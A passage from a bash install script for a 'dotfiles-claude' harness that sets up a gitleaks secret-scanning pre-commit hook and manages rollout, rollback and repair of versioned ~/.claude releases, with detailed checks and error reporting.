  if [ -n "$HOOKS_EFF" ]; then
    HOOKS_SHOWN="$(show_hookspath "$HOOKS_EFF")$HOOKS_NOTE"
  else
    HOOKS_SHOWN="unset$HOOKS_NOTE"
  fi
  HOOKS_RC=0
  HOOKS_DIR=""
  case "$HOOKS_SCOPE" in
    command) HOOKS_RC=4; return 0 ;;
    global) [ -z "${GIT_CONFIG_GLOBAL+set}" ] || { HOOKS_RC=4; return 0; } ;;
    system) [ -z "${GIT_CONFIG_SYSTEM+set}" ] || { HOOKS_RC=4; return 0; } ;;
  esac
  git_hooks_dir_is_ours || HOOKS_RC=$?
}

# rc 2 and 4: say why nothing was judged. (rc 3 is reported once, by the
# "pre-commit is missing or not executable" line that follows.)
hookspath_unverifiable() {
  if [ "$HOOKS_RC" -eq 4 ]; then
    bad "core.hooksPath is $HOOKS_SHOWN, supplied by this run's environment (scope '$HOOKS_SCOPE': git -c, GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT/KEY_n/VALUE_n, or GIT_CONFIG_GLOBAL/GIT_CONFIG_SYSTEM) — not what a plain commit here uses, so install.sh neither judges nor writes it; re-run without it"
  else
    bad "core.hooksPath: could not ask git which hooks directory it searches (no resolvable work tree/git dir for $REPO_DIR, or a git older than 2.31 without 'rev-parse --path-format'; this is $(git --version 2>/dev/null || echo 'no git')) — treating the wiring as NOT ours"
  fi
}

# Writes the canonical spelling to .git/config, then asks git again: a
# higher-precedence source (config.worktree, a later include) can still win
# over .git/config's [core] value, or core.worktree can root the relative
# value somewhere else, and then the write changed nothing git does.
set_hookspath_canonical() {
  act "git config --local core.hooksPath $GIT_HOOKS_DIR"
  do_apply || return 0
  # git can refuse the write (several core.hooksPath values in .git/config:
  # exit 5; a malformed environment config: exit 129). Under `set -e` that
  # would abort before the FAIL summary, so it is reported, not fatal.
  hooks_git -C "$REPO_DIR" config --local core.hooksPath "$GIT_HOOKS_DIR" || {
    bad "could not write core.hooksPath=$GIT_HOOKS_DIR to .git/config (git config exited $?; e.g. .git/config holds several core.hooksPath values, which git will not replace with one) — resolve by hand, then re-run"
    return 0
  }
  hooks_probe
  [ "$HOOKS_RC" -eq 0 ] || bad "set core.hooksPath=$GIT_HOOKS_DIR in .git/config, but git still looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $GIT_HOOKS_DIR/pre-commit (effective core.hooksPath from $(hookspath_origin)); resolve by hand, then re-run"
}

# A hooks directory that is not ours is only a real conflict if it contains an
# actual hook (anything NOT ending .sample — those are git's own inert
# templates, installed by every `git init`/worktree add). Treating "hooksPath
# is set" by itself as a conflict would hard-fail the common case where it is
# pinned to git's own stock hooks dir (git itself, or another tool, can set
# core.hooksPath=<repo>/.git/hooks verbatim). A symlink or hardlink counts like
# any other entry — even one to our own pre-commit — because git runs whatever
# that directory holds. $1 is git's own absolute hooks dir (HOOKS_DIR), never
# a re-resolution of the configured value: resolving a relative value against
# the caller's cwd once judged "no real hook" and silently repointed a real
# Husky install.
hookspath_has_real_hook() {
  local f
  [ -d "$1" ] || return 1
  for f in "$1"/*; do
    [ -e "$f" ] || continue
    case "$f" in
      *.sample) continue ;;
    esac
    return 0
  done
  return 1
}

# Names the real (non-.sample) hooks in hooks dir $1, one per line — used to
# tell a human WHAT would be shadowed, not just that something would be.
list_real_hooks() {
  local f
  [ -d "$1" ] || return 0
  for f in "$1"/*; do
    [ -e "$f" ] || continue
    case "$f" in
      *.sample) continue ;;
    esac
    printf '%s\n' "$f"
  done
}

install_git_hooks() {
  say "== Git hooks (secret-scan pre-commit) =="
  local want="$GIT_HOOKS_DIR"
  hooks_probe
  if [ "$HOOKS_RC" -eq 2 ] || [ "$HOOKS_RC" -eq 4 ]; then
    hookspath_unverifiable
  elif [ "$HOOKS_RC" -eq 3 ]; then
    say "  (core.hooksPath left as is: $want/pre-commit is missing — see below)"
  elif [ "$HOOKS_RC" -eq 0 ] && [ "$HOOKS_EFF" = "$want" ]; then
    ok "core.hooksPath already set to $want$HOOKS_NOTE"
  elif [ -n "$HOOKS_GOT" ] && [ -n "$HOOKS_NOTE" ]; then
    # Set ABOVE .git/config's [core] value (see hooks_probe): a write cannot
    # change what git does, so say where the value lives instead. Still ours
    # = a spelling to fix by hand; not ours = refuse.
    if [ "$HOOKS_RC" -eq 0 ]; then
      warn "core.hooksPath is $HOOKS_SHOWN — the same directory as $want, but install.sh only writes .git/config; normalise it to '$want' at that origin by hand"
    else
      bad "core.hooksPath is $HOOKS_SHOWN — git looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $want/pre-commit; install.sh only writes .git/config, so resolve by hand, then re-run"
    fi
  elif [ "$HOOKS_RC" -eq 0 ]; then
    # Same directory, different spelling (AB#706) — not a conflict. Normalise
    # to the canonical relative spelling, which survives the checkout moving
    # and resolves per-worktree.
    say "  (core.hooksPath was $HOOKS_SHOWN — the same directory as $want, spelled differently)"
    set_hookspath_canonical
  elif hookspath_has_real_hook "$HOOKS_DIR"; then
    # Not ours, and git's hooks dir — the configured one, or (UNSET) git's own
    # .git/hooks, where commit signing, git-lfs or another scanner may live —
    # holds a real hook. Repointing would silently stop it running.
    bad "core.hooksPath is $HOOKS_SHOWN, and git's hooks dir $(show_hookspath "$HOOKS_DIR") already holds a real hook — repointing it to $want would silently stop that hook running; move it under $want/ (or resolve by hand), then re-run"
    say "  shadowed: $(list_real_hooks "$HOOKS_DIR" | tr '\n' ' ')"
  else
    [ -z "$HOOKS_EFF" ] || say "  (core.hooksPath was $HOOKS_SHOWN, which holds no real hook — safe to repoint)"
    set_hookspath_canonical
  fi

  if [ -x "$REPO_DIR/$want/pre-commit" ]; then
    ok "$want/pre-commit is executable"
  else
    bad "$want/pre-commit is missing or not executable"
  fi

  if command -v gitleaks >/dev/null 2>&1; then
    ok "gitleaks is available — the pre-commit scan is active"
  else
    warn "gitleaks is not on PATH — the pre-commit hook will WARN and let commits through unscanned until it is installed (e.g. 'brew install gitleaks')"
  fi
  say ""
}

check_git_hooks() {
  # Same prologue and verdict as install_git_hooks: "ok" means git searches
  # OUR hooks directory, not that some string matched.
  local want="$GIT_HOOKS_DIR" fix
  hooks_probe
  # The advice must match what apply would do: point at install.sh only where
  # apply would fix it, never for a state apply refuses ("resolve by hand").
  fix="run 'bash scripts/install.sh'"
  if [ -n "$HOOKS_GOT" ] && [ -n "$HOOKS_NOTE" ]; then
    fix="install.sh only writes .git/config, so resolve by hand at that origin"
  elif [ "$HOOKS_RC" -eq 1 ] && hookspath_has_real_hook "$HOOKS_DIR"; then
    fix="that directory holds a real hook install.sh will not repoint over, so resolve by hand"
  fi
  if [ "$HOOKS_RC" -eq 2 ] || [ "$HOOKS_RC" -eq 4 ]; then
    hookspath_unverifiable
  elif [ "$HOOKS_RC" -eq 3 ]; then
    say "  (core.hooksPath not judged: $want/pre-commit is missing — see below)"
  elif [ "$HOOKS_RC" -eq 0 ] && [ "$HOOKS_EFF" = "$want" ]; then
    ok "core.hooksPath is $want$HOOKS_NOTE"
  elif [ "$HOOKS_RC" -eq 0 ]; then
    # Works today, so not a failure (Claude Code's absolute rewrite lands here
    # and must keep --check green) — but only the relative spelling is pinned
    # to this checkout: an absolute or symlinked spelling resolves through
    # whatever that path names at commit time, and a symlink on it can be
    # repointed later without touching git config at all.
    warn "core.hooksPath is $HOOKS_SHOWN — the same directory as $want, so git runs its pre-commit today, but a spelling other than '$want' can be repointed later (e.g. through a symlink); $fix"
  else
    bad "core.hooksPath is $HOOKS_SHOWN (expected $want) — git looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $want/pre-commit; $fix"
  fi
  if [ -x "$REPO_DIR/$want/pre-commit" ]; then
    ok "$want/pre-commit is executable"
  else
    bad "$want/pre-commit is missing or not executable"
  fi
  if command -v gitleaks >/dev/null 2>&1; then
    ok "gitleaks is available — the pre-commit scan is active"
  else
    warn "gitleaks is not on PATH — pre-commit secret scanning is inert on this machine until it is installed"
  fi
}

# ── Deprecation notice ────────────────────────────────────────────────────────
# We never edit the user's shell rc — just tell them what to remove.
deprecation_notice() {
  local rc="$HOME/.zshrc"
  [ -f "$rc" ] || return 0
  grep -qE 'shell-sync\.sh|^[[:space:]]*claude\(\)' "$rc" || return 0
  say "== Deprecation =="
  warn "$rc still wires up the retired auto-sync wrapper."
  say "  Remove the 'source .../shell-sync.sh' line (and any claude() wrapper) by hand."
  say "  The harness in effect is now a release: roll one out with"
  say "  'bash scripts/install.sh --release <tag>' from any clone."
  say ""
}

# ── Modes: rollout, rollback, repair ─────────────────────────────────────────
# Project the release SRC_DIR names into ~/.claude (writes only when APPLY).
apply_pass() {
  migrate_from_symlink || return 0
  project_tree
  generate_settings
  seed_secrets
  register_mcp
}

# Judge the release SRC_DIR names against this machine WITHOUT writing, before
# it is put into effect: a link that cannot be made, a forge or skills source
# that is refused, settings that do not render. Any failure keeps the release
# in effect unchanged. Its output is the apply pass's, so it is not repeated;
# its failures are listed by the caller's verdict.
preflight() {
  local saved="$APPLY"
  APPLY=0 PREFLIGHT=1
  {
    migrate_from_symlink || true
    project_tree
    generate_settings
  } >/dev/null 2>&1
  APPLY="$saved" PREFLIGHT=0 VIRTUAL_MIGRATION=0
  VIRTUAL_MIGRATED_PATHS=()
}

# Name the pointer's release, or "none", for messages.
current_or_none() {
  local rc=0
  release_pointer current >/dev/null 2>&1 || rc=$?
  if [ "$rc" -eq 0 ]; then printf '%s' "$REL_TAG"; else printf 'none'; fi
}

# --release <tag>: verify it is published, export it into a staging directory
# in the store, write its manifest, judge it (preflight), then — the commit
# point — rename it into releases/, record the old release as `previous` and
# replace `current` with one rename. Everything before the last rename leaves
# the release in effect whole.
rollout() {
  local tag="$RELEASE_TAG" rc=0 cur='' retired='' built
  say "== Release $tag =="
  release_verify_tag "$tag" || return 0
  ok "$tag is published: on origin at $REL_COMMIT, reachable from its default branch"
  release_pointer current || rc=$?
  case "$rc" in
    0) cur="$REL_TAG" ;;
    1) ;;
    *) bad "$REL_WHY — a rollout cannot build on this store; resolve by hand"; return 0 ;;
  esac

  if [ "$cur" = "$tag" ]; then
    built="$(jq -r '.commit // empty' "$REL_DIR/$RELEASE_MANIFEST" 2>/dev/null)" || built=''
    if [ "$built" != "$REL_COMMIT" ]; then
      bad "the store's $tag was exported from ${built:-an unknown commit}, but the tag now names $REL_COMMIT — a published release does not move; resolve by hand"
      return 0
    fi
    say "  $tag is already in effect — repairing its installation"
    say ""
    SRC_DIR="$REL_DIR"
    apply_pass
    return 0
  fi

  if [ "$DRY_RUN" -eq 1 ]; then
    act "export $tag ($REL_COMMIT) into $STORE/releases/$tag"
    act "point $STORE/current at releases/$tag${cur:+ (previous: $cur)}"
    say ""
    return 0
  fi

  if ! command -v perl >/dev/null 2>&1; then
    bad "perl is not on PATH — it replaces the current-release link with one rename(2); nothing was changed"
    return 0
  fi
  if ! mkdir -p "$STORE/releases"; then
    bad "could not create $STORE/releases"
    return 0
  fi
  STAGE="$(mktemp -d "$STORE/.staging.XXXXXX")" || { STAGE=''; bad "could not create a staging directory in $STORE"; return 0; }
  chmod 755 "$STAGE"
  release_export "$REL_COMMIT" "$STAGE" "$tag" || return 0
  ok "exported $tag and verified it against its tree ($REL_TREE)"

  SRC_DIR="$STAGE"
  preflight
  if [ "$fail" -ne 0 ]; then
    say "  rollout of $tag refused — the release in effect is unchanged (${cur:-none})"
    return 0
  fi
  ok "preflight: $tag can be put into effect on this machine"

  # The commit point. A stale releases/<tag> (an earlier rollout of it that is
  # neither current nor previous now) is renamed aside, then dropped.
  if [ -e "$STORE/releases/$tag" ] || [ -L "$STORE/releases/$tag" ]; then
    retired="$STORE/.retired.$tag.$$"
    mv "$STORE/releases/$tag" "$retired" || { bad "could not move the stale $STORE/releases/$tag aside"; return 0; }
  fi
  mv "$STAGE" "$STORE/releases/$tag" || { bad "could not move the staged $tag into $STORE/releases"; return 0; }
  STAGE=''
  if [ -n "$cur" ]; then
    store_point previous "$cur" || return 0
  fi
  store_point current "$tag" || return 0
  [ -z "$retired" ] || rm -rf "$retired"
  ok "release in effect: $tag"
  say ""

  SRC_DIR="$(cd -P "$STORE/current" && pwd)"
  apply_pass
}

# --rollback: put `previous` back. `current` is replaced first (one rename), so
# an interruption between the two renames can lose only the pointer back.
rollback() {
  local rc=0 cur prev prevdir why
  release_pointer current || rc=$?
  if [ "$rc" -ne 0 ]; then
    bad "no release is in effect to roll back from${REL_WHY:+ ($REL_WHY)}"
    return 0
  fi
  cur="$REL_TAG"
  rc=0
  release_pointer previous || rc=$?
  if [ "$rc" -ne 0 ]; then
    bad "there is no previous release to roll back to${REL_WHY:+ ($REL_WHY)}"
    return 0
  fi
  prev="$REL_TAG" prevdir="$REL_DIR"
  if [ "$prev" = "$cur" ]; then
    bad "the previous release is the one in effect ($cur) — there is nothing to roll back to"
    return 0
  fi
  if ! why="$(release_manifest_problem "$prevdir" "$prev")"; then
    bad "the previous release $prev $why — it cannot be put back"
    return 0
  fi
  say "== Rollback: $cur → $prev =="
  SRC_DIR="$prevdir"
  if [ "$DRY_RUN" -eq 1 ]; then
    act "point $STORE/current at releases/$prev (previous: $cur)"
    say ""
    apply_pass
    return 0
  fi
  if ! command -v perl >/dev/null 2>&1; then
    bad "perl is not on PATH — it replaces the current-release link with one rename(2); nothing was changed"
    return 0
  fi
  preflight
  if [ "$fail" -ne 0 ]; then
    say "  rollback to $prev refused — the release in effect is unchanged ($cur)"
    return 0
  fi
  store_point current "$prev" || return 0
  store_point previous "$cur" || return 0
  ok "release in effect: $prev (previous: $cur)"
  say ""
  SRC_DIR="$(cd -P "$STORE/current" && pwd)"
  apply_pass
}

# A plain run: repair the installation of the release in effect. It never
# installs the workspace it runs from — with no release in effect it refuses.
repair() {
  local rc=0 why
  release_pointer current || rc=$?
  case "$rc" in
    0) ;;
    1)
      bad "no release is in effect on this machine ($STORE/current is missing) — roll one out first: bash scripts/install.sh --release <tag>. A plain run repairs the release in effect; it never installs the workspace it runs from ($REPO_DIR)."
      return 0
      ;;
    *) bad "$REL_WHY — resolve by hand, then roll a release out"; return 0 ;;
  esac
  if [ -L "$CLAUDE_DIR" ]; then
    bad "$CLAUDE_DIR is still a symlink (the layout before releases) — migrate it by rolling out a release: bash scripts/install.sh --release <tag>"
    return 0
  fi
  if ! why="$(release_manifest_problem "$REL_DIR" "$REL_TAG")"; then
    bad "the release in effect, $REL_TAG, $why — roll it out again"
    return 0
  fi
  say "== Repair: release in effect $REL_TAG (the workspace $REPO_DIR is not installed) =="
  say ""
  SRC_DIR="$REL_DIR"
  apply_pass
}

# The clone's own git-hooks wiring (AB#523/AB#706), after the machine's step
# has succeeded. It describes the workspace, not the harness in effect, so it
# never decides WHICH release is in effect — but a wiring install.sh refuses
# (a real hook it will not shadow, an override it cannot write over, a write
# git refuses) is a failure of this run, never a warning: the run exits
# non-zero with the summary, and that summary names the release in effect and
# says the rollout, rollback or repair itself reported no problem (main).
WORKSPACE_FINDINGS=0
workspace_step() {
  local before="${#failures[@]}"
  [ -e "$REPO_DIR/.git" ] || return 0
  install_git_hooks
  WORKSPACE_FINDINGS=$(( ${#failures[@]} - before ))
}

# ── Main ──────────────────────────────────────────────────────────────────────
main() {
  if [ "$MODE" = print-projection ]; then
    print_projection
    return 0
  fi

  local label="$MODE"
  [ "$DRY_RUN" -eq 0 ] || label="$MODE, dry run"
  say "dotfiles-claude install ($label)"
  say "  workspace: $REPO_DIR"
  say "  runtime:   $CLAUDE_DIR"

  refuse_source_overrides

  if [ "$MODE" = check-workspace ]; then
    say ""
    check_workspace
    return $?
  fi

  store_resolve || true
  say "  store:     ${STORE:-(none)}"
  say ""
  LINK_ROOT="$STORE/current"

  if [ "$MODE" = check ]; then
    check_projection
    return $?
  fi

  # The mode drivers record a refusal with bad() and return 0, so errexit stays
  # live inside them (an unexpected failure still aborts) and this verdict is
  # still reached for an expected one.
  if [ "$fail" -eq 0 ]; then
    trap release_cleanup EXIT
    case "$MODE" in
      release)  rollout ;;
      rollback) rollback ;;
      *)        repair ;;
    esac
  fi

  # The workspace step runs only after a machine step that succeeded, so its
  # findings are the only failures when it reports any (the summary relies on
  # that). After a failed machine step the clone is left alone and not judged.
  if [ "$fail" -eq 0 ]; then
    workspace_step
    deprecation_notice
  elif [ -e "$REPO_DIR/.git" ]; then
    say "(this clone's git wiring was not judged: the $MODE step failed — see: bash scripts/install.sh --check-workspace)"
  fi

  if [ "$fail" -ne 0 ]; then
    say "install FAILED (${#failures[@]} problem(s)) — release in effect: $(current_or_none):"
    printf '  - %s\n' "${failures[@]}"
    if [ "$WORKSPACE_FINDINGS" -gt 0 ]; then
      say "  The $MODE step itself reported no problem; every problem above is this clone's git wiring ($REPO_DIR), and nothing there was clobbered — resolve it, then re-run (see: bash scripts/install.sh --check-workspace)."
    fi
    return 1
  fi

  if [ "$DRY_RUN" -eq 1 ]; then
    say "dry run — nothing was changed."
  else
    say "Done — release in effect: $(current_or_none). Verify with: bash scripts/install.sh --check"
  fi
}

# Run main only when executed, not when sourced, so tests can source this file
# and call individual functions (e.g. read_env_value) without running an install.
#
# CAVEAT: source it with NO ARGUMENTS. The argument parser above runs at source
# time regardless of this guard, so `source install.sh --check` still sets MODE,
# and an unrecognised argument still calls `exit 2` — which, when sourced, exits
# the CALLING shell. Sourcing is a test affordance, not a general API.
if [ "${BASH_SOURCE[0]}" = "${0}" ]; then
  main
  exit $?
fi
